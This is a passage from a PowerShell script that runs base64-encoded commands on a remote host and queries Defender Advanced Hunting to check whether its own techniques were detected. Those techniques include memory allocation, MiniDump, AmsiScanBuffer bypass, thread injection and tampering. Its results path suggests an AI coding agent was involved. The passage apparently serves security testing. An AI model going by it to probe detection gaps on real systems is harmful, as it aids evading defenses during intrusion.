    "$($proc.ProcessName):$($_.LocalPort)->$($_.RemoteAddress):$($_.RemotePort)"
}) -join '; '

$result | ConvertTo-Json -Depth 3
'@

$fs1Result = Execute-B64 $fs1 $fs1Code 'iter3_fs1_cross_os' 120
Log-Result 'S7_T2_FS1_DEEP' $fs1Result $(if ($fs1Result -match 'FS1') { 'SUCCESS' } else { 'FAILED' })

########################################################################
# SECTION 8: Detection Gap Analysis — Comprehensive AH Sweep
########################################################################
Write-Output "`n=== SECTION 8: DETECTION GAP ANALYSIS ==="

# S8_T1: All events from our LR sessions in last 2h across ALL event types
$q8_1 = "union DeviceProcessEvents, DeviceFileEvents, DeviceNetworkEvents, DeviceRegistryEvents, DeviceEvents | where DeviceName has 'ws4' | where Timestamp > ago(2h) | where InitiatingProcessParentFileName has 'senseir' or InitiatingProcessFileName has 'powershell' | summarize EventCount=count() by TableName=`$table | order by EventCount desc"
$r8_1 = Run-AH $q8_1
Log-Result 'S8_T1_EVENT_SUMMARY' $r8_1 $(if ($r8_1 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 5

# S8_T2: Specifically look for AMSI-related events
$q8_2 = "DeviceEvents | where DeviceName has 'ws4' | where Timestamp > ago(4h) | where ActionType has 'Antivirus' or ActionType has 'Amsi' or ActionType has 'TamperingAttempt' | summarize count() by ActionType"
$r8_2 = Run-AH $q8_2
Log-Result 'S8_T2_AMSI_EVENTS' $r8_2 $(if ($r8_2 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 5

# S8_T3: Look for any alerts generated in last 24h for this tenant
$q8_3 = "DeviceEvents | where Timestamp > ago(24h) | where ActionType has 'Alert' | take 10"
$r8_3 = Run-AH $q8_3
Log-Result 'S8_T3_ALERT_EVENTS' $r8_3 $(if ($r8_3 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 5

# S8_T4: Check for our specific techniques in telemetry
$q8_4 = "DeviceProcessEvents | where DeviceName has 'ws4' | where Timestamp > ago(2h) | where ProcessCommandLine has 'VirtualAlloc' or ProcessCommandLine has 'MiniDump' or ProcessCommandLine has 'AmsiScanBuffer' or ProcessCommandLine has 'NtCreateThread' | project Timestamp, FileName, ProcessCommandLine | take 10"
$r8_4 = Run-AH $q8_4
Log-Result 'S8_T4_TECHNIQUE_TELEMETRY' $r8_4 $(if ($r8_4 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

Start-Sleep 5

# S8_T5: DeviceEvents for all ws4 in last 2h - broad sweep
$q8_5 = "DeviceEvents | where DeviceName has 'ws4' | where Timestamp > ago(2h) | summarize count() by ActionType | order by count_ desc | take 20"
$r8_5 = Run-AH $q8_5
Log-Result 'S8_T5_ALL_DEVICE_EVENTS' $r8_5 $(if ($r8_5 -match 'AH_ERROR') { 'FAILED' } else { 'SUCCESS' })

########################################################################
# SAVE RESULTS
########################################################################
Write-Output "`n=== SAVING RESULTS ==="
$resultsPath = 'C:\Users\akefa\.claude\plans\iter10_iter3_results.txt'
$results | ConvertTo-Json -Depth 5 | Set-Content $resultsPath -Encoding UTF8
Write-Output "SAVED: $resultsPath"
Write-Output "TOTAL TESTS: $($results.Count)"
$passed = ($results.Values | Where-Object { $_.Status -notin @('FAILED','TIMEOUT') }).Count
$failed = ($results.Values | Where-Object { $_.Status -eq 'FAILED' }).Count
Write-Output "PASSED: $passed FAILED: $failed"
Write-Output "`n=== ITER3 COMPLETE ==="
